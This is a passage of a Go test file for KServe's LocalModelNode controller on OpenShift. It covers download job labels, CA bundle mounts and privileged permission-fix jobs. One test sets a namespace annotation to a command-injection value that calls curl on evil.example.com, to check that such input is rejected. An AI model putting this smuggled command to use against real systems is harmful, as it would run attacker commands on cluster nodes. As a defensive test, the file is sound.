			t.Fatalf("Job object labels must stay untouched: %#v", job.Labels)
		}
	})

	t.Run("stamps the label when the template has no labels", func(t *testing.T) {
		job := downloadJob(nil, nil)
		if err := newReconciler(t).enhanceDownloadJob(context.Background(), job, storageKey); err != nil {
			t.Fatal(err)
		}
		wantLabels := map[string]string{"serving.kserve.io/localmodel-download": "node"}
		if !reflect.DeepEqual(job.Spec.Template.Labels, wantLabels) {
			t.Fatalf("pod template labels = %#v, want exactly the download label", job.Spec.Template.Labels)
		}
	})

	t.Run("policy selector matches only per-node download pods", func(t *testing.T) {
		selector := downloadPolicySelector(t)

		job := downloadJob(nil, nil)
		if err := newReconciler(t).enhanceDownloadJob(context.Background(), job, storageKey); err != nil {
			t.Fatal(err)
		}
		if !selector.Matches(labels.Set(job.Spec.Template.Labels)) {
			t.Fatalf("stamped download pod labels must match the policy selector: %#v", job.Spec.Template.Labels)
		}

		for _, tt := range []struct {
			name      string
			podLabels map[string]string
		}{
			{
				// launchPermissionFixJob puts these on the Job object and leaves the pod
				// template unlabeled (platform_odh.go).
				name:      "permission fix job",
				podLabels: map[string]string{"fix-permissions": "true", "node": "worker-1"},
			},
			{
				// kserve-localmodelnode-agent DaemonSet pod template
				// (charts/kserve-localmodel-resources/files/resources.yaml).
				name: "node agent pod",
				podLabels: map[string]string{
					"app.kubernetes.io/name":  "kserve-localmodelnode-agent",
					"control-plane":           "kserve-localmodelnode-agent",
					"controller-tools.k8s.io": "1.0",
				},
			},
			{
				// Shared-PVC import Job pod templates carry the shared-pvc download role
				// plus the cache identity (reconcilers/sharedpvc_platform_odh.go); the
				// node policy selects only the node role.
				name: "shared pvc import job",
				podLabels: map[string]string{
					constants.DownloadJobLabelKey: constants.DownloadJobLabelValueSharedPVC,
					constants.LocalModelLabel:     "iris",
				},
			},
			{
				// InferenceService predictor pods carry app and component labels
				// (pkg/controller/v1beta1/inferenceservice/components/predictor.go).
				name: "serving pod",
				podLabels: map[string]string{
					"serving.kserve.io/inferenceservice": "iris",
					"component":                          "predictor",
					"app":                                "iris-predictor-default",
				},
			},
		} {
			t.Run(tt.name, func(t *testing.T) {
				if selector.Matches(labels.Set(tt.podLabels)) {
					t.Fatalf("download policy selector must not match %s labels %v", tt.name, tt.podLabels)
				}
			})
		}
	})
}

var _ = Describe("LocalModelNode OCP platform hooks", func() {
	const (
		timeout             = time.Second * 10
		interval            = time.Millisecond * 250
		modelCacheNamespace = "kserve-localmodel-jobs"
		sourceModelUri      = "s3://mybucket/mymodel"
	)
	var (
		modelName = "iris"
		configs   = map[string]string{
			"localModel": fmt.Sprintf(`{
				"jobNamespace": "%s",
				"defaultJobImage": "kserve/storage-initializer:latest",
				"fsGroup": 1000
			}`, modelCacheNamespace),
			"storageInitializer": `{
				"image": "kserve/storage-initializer:latest",
				"cpuRequest": "100m",
				"cpuLimit": "1",
				"memoryRequest": "200Mi",
				"memoryLimit": "1Gi"
			}`,
			"openshiftConfig": `{
				"modelcachePermissionFixImage": "quay.io/opendatahub/kserve-agent:latest"
			}`,
		}
		clusterStorageContainerSpec = v1alpha1.StorageContainerSpec{
			SupportedUriFormats: []v1alpha1.SupportedUriFormat{{Prefix: "s3://"}},
			Container: corev1.Container{
				Name:  "name",
				Image: "image",
				Args: []string{
					"srcURI",
					constants.DefaultModelLocalMountPath,
				},
				TerminationMessagePolicy: corev1.TerminationMessageFallbackToLogsOnError,
				VolumeMounts:             []corev1.VolumeMount{},
			},
		}
		localModelNodeGroupSpec = v1alpha1.LocalModelNodeGroupSpec{
			PersistentVolumeSpec: corev1.PersistentVolumeSpec{
				AccessModes:                   []corev1.PersistentVolumeAccessMode{corev1.ReadWriteOnce},
				VolumeMode:                    ptr.To(corev1.PersistentVolumeFilesystem),
				Capacity:                      corev1.ResourceList{corev1.ResourceStorage: resource.MustParse("2Gi")},
				StorageClassName:              "standard",
				PersistentVolumeReclaimPolicy: corev1.PersistentVolumeReclaimDelete,
				PersistentVolumeSource: corev1.PersistentVolumeSource{
					HostPath: &corev1.HostPathVolumeSource{
						Path: "/models",
						Type: ptr.To(corev1.HostPathDirectory),
					},
				},
				NodeAffinity: &corev1.VolumeNodeAffinity{
					Required: &corev1.NodeSelector{
						NodeSelectorTerms: []corev1.NodeSelectorTerm{
							{
								MatchExpressions: []corev1.NodeSelectorRequirement{
									{
										Key:      "node.kubernetes.io/instance-type",
										Operator: corev1.NodeSelectorOpIn,
										Values:   []string{"gpu"},
									},
								},
							},
						},
					},
				},
			},
			PersistentVolumeClaimSpec: corev1.PersistentVolumeClaimSpec{
				AccessModes: []corev1.PersistentVolumeAccessMode{corev1.ReadWriteOnce},
				Resources:   corev1.VolumeResourceRequirements{Requests: corev1.ResourceList{corev1.ResourceStorage: resource.MustParse("2Gi")}},
			},
		}
	)

	Context("When using OCP platform hooks", func() {
		It("Should mount the ODH CA bundle on a Hugging Face download job", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)
			oldNodeName, oldWritable := nodeName, isModelRootWritable
			DeferCleanup(func() {
				nodeName = oldNodeName
				isModelRootWritable = oldWritable
			})
			fsMock.clear()
			fsHelper = fsMock
			isModelRootWritable = func() bool { return true }

			configMap := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{Name: constants.InferenceServiceConfigMapName, Namespace: constants.KServeNamespace},
				Data:       configs,
			}
			Expect(k8sClient.Create(ctx, configMap)).To(Succeed())
			DeferCleanup(func() { Expect(k8sClient.Delete(ctx, configMap)).To(Succeed()) })

			caBundle := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: modelCacheNamespace},
				Data:       map[string]string{constants.DefaultCaBundleFileName: "test certificate"},
			}
			Expect(k8sClient.Create(ctx, caBundle)).To(Succeed())
			DeferCleanup(func() { Expect(k8sClient.Delete(ctx, caBundle)).To(Succeed()) })
			applicationBundle := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: constants.KServeNamespace},
				Data:       map[string]string{constants.DefaultCaBundleFileName: "test certificate"},
			}
			Expect(k8sClient.Create(ctx, applicationBundle)).To(Succeed())
			DeferCleanup(func() { Expect(k8sClient.Delete(ctx, applicationBundle)).To(Succeed()) })

			nodeName = "worker-hf-odh-ca"
			const modelName = "hf-odh-ca-model"
			const sourceURI = "hf://org/private-model"
			localModelNode := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: nodeName},
				Spec: v1alpha1.LocalModelNodeSpec{LocalModels: []v1alpha1.LocalModelInfo{{
					SourceModelUri: sourceURI,
					ModelName:      modelName,
					NodeGroup:      "gpu",
				}}},
			}
			Expect(k8sClient.Create(ctx, localModelNode)).To(Succeed())
			DeferCleanup(func() { Expect(k8sClient.Delete(ctx, localModelNode)).To(Succeed()) })

			jobs := &batchv1.JobList{}
			Eventually(func() int {
				err := k8sClient.List(ctx, jobs, client.InNamespace(modelCacheNamespace),
					client.MatchingLabels{"model": modelName, "node": nodeName})
				if err != nil {
					return 0
				}
				return len(jobs.Items)
			}, timeout, interval).Should(Equal(1))

			job := jobs.Items[0]
			DeferCleanup(func() { Expect(k8sClient.Delete(ctx, &job)).To(Succeed()) })
			Expect(job.Spec.Template.Spec.Containers).To(HaveLen(1))
			container := job.Spec.Template.Spec.Containers[0]
			Expect(container.Args[0]).To(Equal(sourceURI))
			Expect(container.VolumeMounts).To(ContainElement(corev1.VolumeMount{
				Name: constants.PvcSourceMountName, MountPath: MountPath,
			}))
			Expect(job.Spec.Template.Spec.Volumes).To(ContainElement(HaveField("PersistentVolumeClaim.ClaimName", "hf-odh-ca-model-gpu")))
			Expect(container.VolumeMounts).To(ContainElement(corev1.VolumeMount{
				Name: CaBundleVolumeName, MountPath: constants.DefaultCaBundleVolumeMountPath, ReadOnly: true,
			}))
			Expect(container.Env).To(ContainElement(corev1.EnvVar{
				Name: constants.CaBundleConfigMapNameEnvVarKey, Value: odhCustomCABundleConfigMapName,
			}))
			Expect(container.Env).To(ContainElement(corev1.EnvVar{
				Name: constants.CaBundleVolumeMountPathEnvVarKey, Value: constants.DefaultCaBundleVolumeMountPath,
			}))
			Expect(job.Spec.Template.Spec.Volumes).To(ContainElement(And(
				HaveField("Name", CaBundleVolumeName),
				HaveField("ConfigMap.Name", odhCustomCABundleConfigMapName),
				HaveField("ConfigMap.Optional", Equal(ptr.To(true))),
			)))
		})

		It("Should keep default trust for an empty bundle and reject CA lookup errors before creating a Job", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)
			oldNodeName, oldJobNamespace, oldStorageConfig := nodeName, jobNamespace, storageInitializerConfig
			DeferCleanup(func() {
				nodeName, jobNamespace, storageInitializerConfig = oldNodeName, oldJobNamespace, oldStorageConfig
			})
			nodeName = "worker-ca-lookup"
			jobNamespace = modelCacheNamespace
			storageInitializerConfig = &pkgtypes.StorageInitializerConfig{Image: "kserve/storage-initializer:latest"}

			clientset, err := kubernetes.NewForConfig(cfg)
			Expect(err).NotTo(HaveOccurred())
			reconciler := &LocalModelNodeReconciler{
				Client: k8sClient, APIReader: k8sClient, Clientset: clientset,
				Scheme: k8sClient.Scheme(), Log: ctrl.Log.WithName("ca-lookup-test"),
			}
			emptyModel := v1alpha1.LocalModelInfo{
				SourceModelUri: "hf://org/empty-ca-model", ModelName: "empty-ca-model", NodeGroup: "gpu",
			}
			owner := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: "ca-lookup-owner"},
				Spec:       v1alpha1.LocalModelNodeSpec{LocalModels: []v1alpha1.LocalModelInfo{emptyModel}},
			}
			Expect(k8sClient.Create(ctx, owner)).To(Succeed())
			DeferCleanup(func() { Expect(k8sClient.Delete(ctx, owner)).To(Succeed()) })

			emptyBundle := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{Name: odhCustomCABundleConfigMapName, Namespace: modelCacheNamespace},
				Data:       map[string]string{constants.DefaultCaBundleFileName: "  \n"},
			}
			Expect(k8sClient.Create(ctx, emptyBundle)).To(Succeed())
			DeferCleanup(func() { Expect(k8sClient.Delete(ctx, emptyBundle)).To(Succeed()) })

			job, err := reconciler.launchJob(ctx, *owner, emptyModel)
			Expect(err).NotTo(HaveOccurred())
			DeferCleanup(func() { Expect(k8sClient.Delete(ctx, job)).To(Succeed()) })
			Expect(job.Spec.Template.Spec.Volumes).NotTo(ContainElement(HaveField("Name", CaBundleVolumeName)))
			container := job.Spec.Template.Spec.Containers[0]
			Expect(container.VolumeMounts).NotTo(ContainElement(HaveField("Name", CaBundleVolumeName)))
			Expect(container.Env).NotTo(ContainElement(HaveField("Name", constants.CaBundleConfigMapNameEnvVarKey)))
			Expect(container.Env).NotTo(ContainElement(HaveField("Name", constants.CaBundleVolumeMountPathEnvVarKey)))

			reconciler.APIReader = failingCABundleReader{Reader: k8sClient}
			failedModel := v1alpha1.LocalModelInfo{
				SourceModelUri: "hf://org/unreadable-ca-model", ModelName: "unreadable-ca-model", NodeGroup: "gpu",
			}
			failedJob, err := reconciler.launchJob(ctx, *owner, failedModel)
			Expect(failedJob).To(BeNil())
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("ConfigMap read failed"))
			jobs := &batchv1.JobList{}
			Expect(k8sClient.List(ctx, jobs, client.InNamespace(modelCacheNamespace),
				client.MatchingLabels{"model": failedModel.ModelName, "node": owner.Name})).To(Succeed())
			Expect(jobs.Items).To(BeEmpty())
		})

		It("Should create download job with cleared SubPath and explicit Args path", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)
			fsMock.clear()
			storageKey := v1alpha1.GetStorageKey(sourceModelUri)
			fsMock.mockModel(&MockFileInfo{name: storageKey, isDir: true})

			configMap := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{
					Name:      constants.InferenceServiceConfigMapName,
					Namespace: constants.KServeNamespace,
				},
				Data: configs,
			}
			Expect(k8sClient.Create(ctx, configMap)).NotTo(HaveOccurred())
			defer k8sClient.Delete(ctx, configMap)

			clusterStorageContainer := &v1alpha1.ClusterStorageContainer{
				ObjectMeta: metav1.ObjectMeta{Name: "test-ocp-subpath"},
				Spec:       clusterStorageContainerSpec,
			}
			Expect(k8sClient.Create(ctx, clusterStorageContainer)).Should(Succeed())
			defer k8sClient.Delete(ctx, clusterStorageContainer)

			nodeGroup := &v1alpha1.LocalModelNodeGroup{
				ObjectMeta: metav1.ObjectMeta{Name: "gpu"},
				Spec:       localModelNodeGroupSpec,
			}
			Expect(k8sClient.Create(ctx, nodeGroup)).Should(Succeed())
			defer k8sClient.Delete(ctx, nodeGroup)

			nodeName = "worker-ocp-subpath"
			node := &corev1.Node{
				ObjectMeta: metav1.ObjectMeta{
					Name:   nodeName,
					Labels: map[string]string{"node.kubernetes.io/instance-type": "gpu"},
				},
				Status: corev1.NodeStatus{
					Conditions: []corev1.NodeCondition{
						{Type: corev1.NodeReady, Status: corev1.ConditionTrue},
					},
				},
			}
			Expect(k8sClient.Create(ctx, node)).Should(Succeed())
			defer k8sClient.Delete(ctx, node)

			localModelNode := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: nodeName},
				Spec: v1alpha1.LocalModelNodeSpec{
					LocalModels: []v1alpha1.LocalModelInfo{
						{
							SourceModelUri: sourceModelUri,
							ModelName:      modelName,
						},
					},
				},
			}
			Expect(k8sClient.Create(ctx, localModelNode)).Should(Succeed())
			defer k8sClient.Delete(ctx, localModelNode)

			jobs := &batchv1.JobList{}
			labelSelector := map[string]string{
				"model": modelName,
				"node":  nodeName,
			}
			Eventually(func() bool {
				err := k8sClient.List(ctx, jobs, client.InNamespace(modelCacheNamespace), client.MatchingLabels(labelSelector))
				return err == nil && len(jobs.Items) == 1
			}, timeout, interval).Should(BeTrue(), "Download job should be created")

			job := &jobs.Items[0]
			Expect(job.Spec.Template.Spec.Containers).To(HaveLen(1))
			container := job.Spec.Template.Spec.Containers[0]
			Expect(container.VolumeMounts).To(HaveLen(1))
			Expect(container.VolumeMounts[0].SubPath).To(BeEmpty(),
				"Download job should not use SubPath, to allow FSGroup to apply permissions")
			Expect(container.Args).To(Equal([]string{sourceModelUri, filepath.Join(MountPath, "models", storageKey)}),
				"Download destination should include storageKey subdirectory")
			Expect(job.Spec.Template.Spec.ServiceAccountName).To(Equal("kserve-localmodelnode-agent"))
			Expect(job.Spec.Template.Spec.Volumes).NotTo(ContainElement(HaveField("Name", CaBundleVolumeName)))
			Expect(container.Env).NotTo(ContainElement(HaveField("Name", constants.CaBundleConfigMapNameEnvVarKey)))
			Expect(container.Env).NotTo(ContainElement(HaveField("Name", constants.CaBundleVolumeMountPathEnvVarKey)))
		})

		It("Should create permission fix job with single container when filesystem is not writable", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)

			fsMock = &mockFileSystem{
				subDirs: []os.DirEntry{},
			}
			fsHelper = fsMock
			// Simulate a root-owned volume that the agent can't write to, triggering the permission-fix job flow
			isModelRootWritable = func() bool { return false }

			configMap := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{
					Name:      constants.InferenceServiceConfigMapName,
					Namespace: constants.KServeNamespace,
				},
				Data: configs,
			}
			Expect(k8sClient.Create(ctx, configMap)).NotTo(HaveOccurred())
			defer k8sClient.Delete(ctx, configMap)

			nodeName = "worker-perm-fix"
			node := &corev1.Node{
				ObjectMeta: metav1.ObjectMeta{
					Name:   nodeName,
					Labels: map[string]string{"node.kubernetes.io/instance-type": "gpu"},
				},
				Status: corev1.NodeStatus{
					Conditions: []corev1.NodeCondition{
						{Type: corev1.NodeReady, Status: corev1.ConditionTrue},
					},
				},
			}
			Expect(k8sClient.Create(ctx, node)).Should(Succeed())
			defer k8sClient.Delete(ctx, node)

			localModelNode := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: nodeName},
				Spec: v1alpha1.LocalModelNodeSpec{
					LocalModels: []v1alpha1.LocalModelInfo{},
				},
			}
			Expect(k8sClient.Create(ctx, localModelNode)).Should(Succeed())
			defer k8sClient.Delete(ctx, localModelNode)

			// Wait for permission fix job
			jobs := &batchv1.JobList{}
			fixLabels := map[string]string{
				"fix-permissions": "true",
				"node":            nodeName,
			}
			Eventually(func() bool {
				err := k8sClient.List(ctx, jobs, client.InNamespace(modelCacheNamespace), client.MatchingLabels(fixLabels))
				return err == nil && len(jobs.Items) == 1
			}, timeout, interval).Should(BeTrue(), "Permission fix job should be created")

			job := &jobs.Items[0]

			// Verify dedicated service account
			Expect(job.Spec.Template.Spec.ServiceAccountName).To(Equal("kserve-localmodel-permfix"))

			// Verify no init containers
			Expect(job.Spec.Template.Spec.InitContainers).To(BeEmpty())

			// Verify single main container with sh -c script
			Expect(job.Spec.Template.Spec.Containers).To(HaveLen(1))
			container := job.Spec.Template.Spec.Containers[0]
			Expect(container.Name).To(Equal("fix-permissions"))
			Expect(container.Command).To(Equal([]string{
				"sh", "-c",
				`set -eu; chown -R "$FIX_UID:$FIX_GID" "$TARGET" && chcon -R -t container_file_t -l s0 "$TARGET"`,
			}), "Relabel must target the shared category-less MCS level (s0), not a namespace MCS")

			// Verify env vars — MCS_LEVEL is no longer passed; the shared level is a constant in the script
			envMap := map[string]string{}
			for _, e := range container.Env {
				envMap[e.Name] = e.Value
			}
			Expect(envMap).To(HaveKeyWithValue("FIX_UID", "1000"))
			Expect(envMap).To(HaveKeyWithValue("FIX_GID", "1000"))
			Expect(envMap).To(HaveKeyWithValue("TARGET", MountPath))
			Expect(envMap).NotTo(HaveKey("MCS_LEVEL"),
				"MCS_LEVEL env must not be set — the relabel level is the shared s0 constant")

			// Verify the permfix pod itself runs at the shared level
			Expect(job.Spec.Template.Spec.SecurityContext.SELinuxOptions).NotTo(BeNil())
			Expect(job.Spec.Template.Spec.SecurityContext.SELinuxOptions.Level).To(Equal("s0"))
			Expect(job.Spec.Template.Spec.SecurityContext.SELinuxOptions.Type).To(Equal("spc_t"))

			// Verify resource limits
			Expect(container.Resources.Requests).NotTo(BeEmpty())
			Expect(container.Resources.Limits).NotTo(BeEmpty())

			// Verify blast radius controls
			Expect(job.Spec.ActiveDeadlineSeconds).To(Equal(ptr.To(int64(120))),
				"Job should have ActiveDeadlineSeconds to limit privileged pod lifetime")

			// Verify seccomp profile
			Expect(job.Spec.Template.Spec.SecurityContext.SeccompProfile).NotTo(BeNil(),
				"Pod should have a seccomp profile")
			Expect(job.Spec.Template.Spec.SecurityContext.SeccompProfile.Type).To(
				Equal(corev1.SeccompProfileTypeRuntimeDefault))

			// Reset writable for cleanup
			isModelRootWritable = func() bool { return true }
		})

		It("Should skip permission fix when filesystem is writable", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)
			fsMock.clear()
			// Simulate a volume that's already writable, so the reconciler skips the permission-fix job
			isModelRootWritable = func() bool { return true }
			fsHelper = fsMock
			storageKey := v1alpha1.GetStorageKey(sourceModelUri)
			fsMock.mockModel(&MockFileInfo{name: storageKey, isDir: true})

			configMap := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{
					Name:      constants.InferenceServiceConfigMapName,
					Namespace: constants.KServeNamespace,
				},
				Data: configs,
			}
			Expect(k8sClient.Create(ctx, configMap)).NotTo(HaveOccurred())
			defer k8sClient.Delete(ctx, configMap)

			clusterStorageContainer := &v1alpha1.ClusterStorageContainer{
				ObjectMeta: metav1.ObjectMeta{Name: "test-ocp-writable"},
				Spec:       clusterStorageContainerSpec,
			}
			Expect(k8sClient.Create(ctx, clusterStorageContainer)).Should(Succeed())
			defer k8sClient.Delete(ctx, clusterStorageContainer)

			nodeGroup := &v1alpha1.LocalModelNodeGroup{
				ObjectMeta: metav1.ObjectMeta{Name: "gpu"},
				Spec:       localModelNodeGroupSpec,
			}
			Expect(k8sClient.Create(ctx, nodeGroup)).Should(Succeed())
			defer k8sClient.Delete(ctx, nodeGroup)

			nodeName = "worker-ocp-writable"
			node := &corev1.Node{
				ObjectMeta: metav1.ObjectMeta{
					Name:   nodeName,
					Labels: map[string]string{"node.kubernetes.io/instance-type": "gpu"},
				},
				Status: corev1.NodeStatus{
					Conditions: []corev1.NodeCondition{
						{Type: corev1.NodeReady, Status: corev1.ConditionTrue},
					},
				},
			}
			Expect(k8sClient.Create(ctx, node)).Should(Succeed())
			defer k8sClient.Delete(ctx, node)

			localModelNode := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: nodeName},
				Spec: v1alpha1.LocalModelNodeSpec{
					LocalModels: []v1alpha1.LocalModelInfo{
						{
							SourceModelUri: sourceModelUri,
							ModelName:      modelName,
						},
					},
				},
			}
			Expect(k8sClient.Create(ctx, localModelNode)).Should(Succeed())
			defer k8sClient.Delete(ctx, localModelNode)

			// Wait for download job (proves reconcile ran)
			jobs := &batchv1.JobList{}
			labelSelector := map[string]string{
				"model": modelName,
				"node":  nodeName,
			}
			Eventually(func() bool {
				err := k8sClient.List(ctx, jobs, client.InNamespace(modelCacheNamespace), client.MatchingLabels(labelSelector))
				return err == nil && len(jobs.Items) == 1
			}, timeout, interval).Should(BeTrue(), "Download job should be created")

			// Assert no permission fix jobs exist
			fixJobs := &batchv1.JobList{}
			fixLabels := map[string]string{
				"fix-permissions": "true",
				"node":            nodeName,
			}
			err := k8sClient.List(ctx, fixJobs, client.InNamespace(modelCacheNamespace), client.MatchingLabels(fixLabels))
			Expect(err).ShouldNot(HaveOccurred())
			Expect(fixJobs.Items).To(BeEmpty(), "No permission fix jobs should exist when filesystem is writable")
		})

		It("Should launch permission fix job when subdirectories have permission issues", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)

			fsMock = &mockFileSystem{
				subDirs: []os.DirEntry{},
			}
			fsHelper = fsMock
			isModelRootWritable = func() bool { return true }

			// Point modelsRootFolder to a real temp dir with a broken subdirectory
			tmpDir, err := os.MkdirTemp("", "modelcache-subdir-perm-*")
			Expect(err).NotTo(HaveOccurred())
			defer os.RemoveAll(tmpDir)
			brokenSubdir := filepath.Join(tmpDir, "model-broken")
			Expect(os.Mkdir(brokenSubdir, 0o000)).To(Succeed())
			defer os.Chmod(brokenSubdir, 0o755) //nolint
			savedModelsRoot := modelsRootFolder
			modelsRootFolder = tmpDir
			defer func() { modelsRootFolder = savedModelsRoot }()

			configMap := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{
					Name:      constants.InferenceServiceConfigMapName,
					Namespace: constants.KServeNamespace,
				},
				Data: configs,
			}
			Expect(k8sClient.Create(ctx, configMap)).NotTo(HaveOccurred())
			defer k8sClient.Delete(ctx, configMap)

			nodeName = "worker-subdir-perm"
			node := &corev1.Node{
				ObjectMeta: metav1.ObjectMeta{
					Name:   nodeName,
					Labels: map[string]string{"node.kubernetes.io/instance-type": "gpu"},
				},
				Status: corev1.NodeStatus{
					Conditions: []corev1.NodeCondition{
						{Type: corev1.NodeReady, Status: corev1.ConditionTrue},
					},
				},
			}
			Expect(k8sClient.Create(ctx, node)).Should(Succeed())
			defer k8sClient.Delete(ctx, node)

			localModelNode := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: nodeName},
				Spec: v1alpha1.LocalModelNodeSpec{
					LocalModels: []v1alpha1.LocalModelInfo{},
				},
			}
			Expect(k8sClient.Create(ctx, localModelNode)).Should(Succeed())
			defer k8sClient.Delete(ctx, localModelNode)

			jobs := &batchv1.JobList{}
			fixLabels := map[string]string{
				"fix-permissions": "true",
				"node":            nodeName,
			}
			Eventually(func() bool {
				err := k8sClient.List(ctx, jobs, client.InNamespace(modelCacheNamespace), client.MatchingLabels(fixLabels))
				return err == nil && len(jobs.Items) == 1
			}, timeout, interval).Should(BeTrue(),
				"Permission fix job should be created when subdirectories have permission issues despite root being writable")

			isModelRootWritable = func() bool { return true }
		})

		It("Should fall back to process UID when FSGroup is not configured", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)

			fsMock = &mockFileSystem{
				subDirs: []os.DirEntry{},
			}
			fsHelper = fsMock
			isModelRootWritable = func() bool { return false }

			// Save and clear FSGroup
			savedFSGroup := FSGroup
			FSGroup = nil
			defer func() { FSGroup = savedFSGroup }()

			configsNoFSGroup := map[string]string{
				"localModel": fmt.Sprintf(`{
					"jobNamespace": "%s",
					"defaultJobImage": "kserve/storage-initializer:latest"
				}`, modelCacheNamespace),
				"storageInitializer": configs["storageInitializer"],
				"openshiftConfig": `{
					"modelcachePermissionFixImage": "quay.io/opendatahub/kserve-agent:latest"
				}`,
			}

			configMap := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{
					Name:      constants.InferenceServiceConfigMapName,
					Namespace: constants.KServeNamespace,
				},
				Data: configsNoFSGroup,
			}
			Expect(k8sClient.Create(ctx, configMap)).NotTo(HaveOccurred())
			defer k8sClient.Delete(ctx, configMap)

			nodeName = "worker-no-fsgroup"
			node := &corev1.Node{
				ObjectMeta: metav1.ObjectMeta{
					Name:   nodeName,
					Labels: map[string]string{"node.kubernetes.io/instance-type": "gpu"},
				},
				Status: corev1.NodeStatus{
					Conditions: []corev1.NodeCondition{
						{Type: corev1.NodeReady, Status: corev1.ConditionTrue},
					},
				},
			}
			Expect(k8sClient.Create(ctx, node)).Should(Succeed())
			defer k8sClient.Delete(ctx, node)

			localModelNode := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: nodeName},
				Spec: v1alpha1.LocalModelNodeSpec{
					LocalModels: []v1alpha1.LocalModelInfo{},
				},
			}
			Expect(k8sClient.Create(ctx, localModelNode)).Should(Succeed())
			defer k8sClient.Delete(ctx, localModelNode)

			jobs := &batchv1.JobList{}
			fixLabels := map[string]string{
				"fix-permissions": "true",
				"node":            nodeName,
			}
			Eventually(func() bool {
				err := k8sClient.List(ctx, jobs, client.InNamespace(modelCacheNamespace), client.MatchingLabels(fixLabels))
				return err == nil && len(jobs.Items) == 1
			}, timeout, interval).Should(BeTrue(), "Permission fix job should be created")

			job := &jobs.Items[0]
			container := job.Spec.Template.Spec.Containers[0]
			envMap := map[string]string{}
			for _, e := range container.Env {
				envMap[e.Name] = e.Value
			}
			Expect(envMap).To(HaveKeyWithValue("FIX_UID", strconv.Itoa(os.Getuid())),
				"FIX_UID should fall back to process UID when FSGroup is nil")
			Expect(envMap).To(HaveKeyWithValue("FIX_GID", strconv.Itoa(os.Getgid())),
				"FIX_GID should fall back to process GID when FSGroup is nil")

			isModelRootWritable = func() bool { return true }
		})

		It("Should reject invalid MCS level from namespace annotation via the download job", func() {
			ctx, cancel := context.WithCancel(context.Background())
			DeferCleanup(cancel)
			fsMock.clear()
			isModelRootWritable = func() bool { return true }
			fsHelper = fsMock
			storageKey := v1alpha1.GetStorageKey(sourceModelUri)
			fsMock.mockModel(&MockFileInfo{name: storageKey, isDir: true})

			// Patch jobNamespace with an invalid MCS level (injection attempt). enhanceDownloadJob
			// resolves the download pod's MCS from this annotation (SCC MustRunAs admission) and
			// must reject a malformed value rather than let it reach a shell argument. With the
			// shared-label fix, resolveMCSLevel no longer runs on the permission-fix path, so this
			// rejection guard now lives only on the download path.
			existingNs := &corev1.Namespace{}
			Expect(k8sClient.Get(ctx, types.NamespacedName{Name: modelCacheNamespace}, existingNs)).Should(Succeed())
			patch := client.MergeFrom(existingNs.DeepCopy())
			if existingNs.Annotations == nil {
				existingNs.Annotations = map[string]string{}
			}
			existingNs.Annotations["openshift.io/sa.scc.mcs"] = "s0:c1,c2 ; curl http://evil.example.com #"
			Expect(k8sClient.Patch(ctx, existingNs, patch)).Should(Succeed())
			defer func() {
				ns := &corev1.Namespace{}
				_ = k8sClient.Get(ctx, types.NamespacedName{Name: modelCacheNamespace}, ns)
				p := client.MergeFrom(ns.DeepCopy())
				delete(ns.Annotations, "openshift.io/sa.scc.mcs")
				_ = k8sClient.Patch(ctx, ns, p)
			}()

			configMap := &corev1.ConfigMap{
				ObjectMeta: metav1.ObjectMeta{
					Name:      constants.InferenceServiceConfigMapName,
					Namespace: constants.KServeNamespace,
				},
				Data: configs,
			}
			Expect(k8sClient.Create(ctx, configMap)).NotTo(HaveOccurred())
			defer k8sClient.Delete(ctx, configMap)

			clusterStorageContainer := &v1alpha1.ClusterStorageContainer{
				ObjectMeta: metav1.ObjectMeta{Name: "test-ocp-invalid-mcs"},
				Spec:       clusterStorageContainerSpec,
			}
			Expect(k8sClient.Create(ctx, clusterStorageContainer)).Should(Succeed())
			defer k8sClient.Delete(ctx, clusterStorageContainer)

			nodeGroup := &v1alpha1.LocalModelNodeGroup{
				ObjectMeta: metav1.ObjectMeta{Name: "gpu"},
				Spec:       localModelNodeGroupSpec,
			}
			Expect(k8sClient.Create(ctx, nodeGroup)).Should(Succeed())
			defer k8sClient.Delete(ctx, nodeGroup)

			nodeName = "worker-invalid-mcs"
			node := &corev1.Node{
				ObjectMeta: metav1.ObjectMeta{
					Name:   nodeName,
					Labels: map[string]string{"node.kubernetes.io/instance-type": "gpu"},
				},
				Status: corev1.NodeStatus{
					Conditions: []corev1.NodeCondition{
						{Type: corev1.NodeReady, Status: corev1.ConditionTrue},
					},
				},
			}
			Expect(k8sClient.Create(ctx, node)).Should(Succeed())
			defer k8sClient.Delete(ctx, node)

			localModelNode := &v1alpha1.LocalModelNode{
				ObjectMeta: metav1.ObjectMeta{Name: nodeName},
				Spec: v1alpha1.LocalModelNodeSpec{
					LocalModels: []v1alpha1.LocalModelInfo{
						{SourceModelUri: sourceModelUri, ModelName: modelName},
					},
				},
			}
			Expect(k8sClient.Create(ctx, localModelNode)).Should(Succeed())
			defer k8sClient.Delete(ctx, localModelNode)

